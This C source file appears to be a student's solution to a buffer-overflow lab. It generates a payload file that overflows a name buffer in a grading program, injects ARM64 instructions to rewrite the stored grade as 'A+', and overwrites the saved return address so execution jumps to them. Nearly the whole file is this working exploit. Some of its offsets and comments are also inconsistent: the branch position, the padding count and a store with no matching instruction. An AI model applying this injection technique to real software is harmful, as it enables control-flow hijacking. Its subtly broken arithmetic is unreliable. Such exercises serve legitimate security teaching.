/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Produces a file called dataA that uses injected ARM64 instructions */
/* to modify the grade-related data in memory. The instructions       */
/* construct the bytes for an A+ grade and redirect execution to the  */
/* original program.                                                  */
/* Author: Lakshit Ahuja                                              */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"

/*
 * Interactive behavior:
 * Accepts no command-line arguments and reads no input from stdin.
 * Writes a binary input payload to the file dataA, writes no output
 * to stdout, and returns 0 upon successful completion.
 */
int main(void) {
    FILE *psFile;
    size_t i, padding;
    unsigned long ulData, shellcode_addr, pc_addr;
    unsigned int uiData;
    char name[] = "Lakshit";

    psFile = fopen("dataA", "w");

    /* Write name and null terminator, then pad */
    fwrite(name, sizeof(char), sizeof(name), psFile);
    padding = (4 - (sizeof(name) % 4)) % 4;
    for (i = 0; i < padding; i++) {
        putc('\0', psFile);
    }

    shellcode_addr = 0x420058UL + sizeof(name) + padding;

    /* mov w2, #0x00002B41 ('A+\0', little endian) */
    pc_addr = shellcode_addr;
    uiData = MiniAssembler_mov(2, 0x2B41);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* adr x1, 0x420044 */
    pc_addr = shellcode_addr + 1U * sizeof(unsigned int);
    uiData = MiniAssembler_adr(1, 0x420044UL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* str w2, [x1] */
    uiData = MiniAssembler_strb(2, 1);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* mov w2, #0x00007325 ('%s\0', little endian) */
    pc_addr = shellcode_addr;
    uiData = MiniAssembler_mov(2, 0x7325);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* b 0x40089c (<main+64>) */
    pc_addr = shellcode_addr + 3U * sizeof(unsigned int);
    uiData = MiniAssembler_b(0x40089cUL, pc_addr);
    fwrite(&uiData, sizeof(unsigned int), 1, psFile);

    /* Pad before overwriting getName's x30 */
    for (i = 0; i < (48 - sizeof(name) - padding - 4U * sizeof(unsigned int)); i++) {
        putc('\0', psFile);
    }

    /* Overwrite getName's x30 */
    ulData = shellcode_addr;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    fclose(psFile);
    return 0;
}
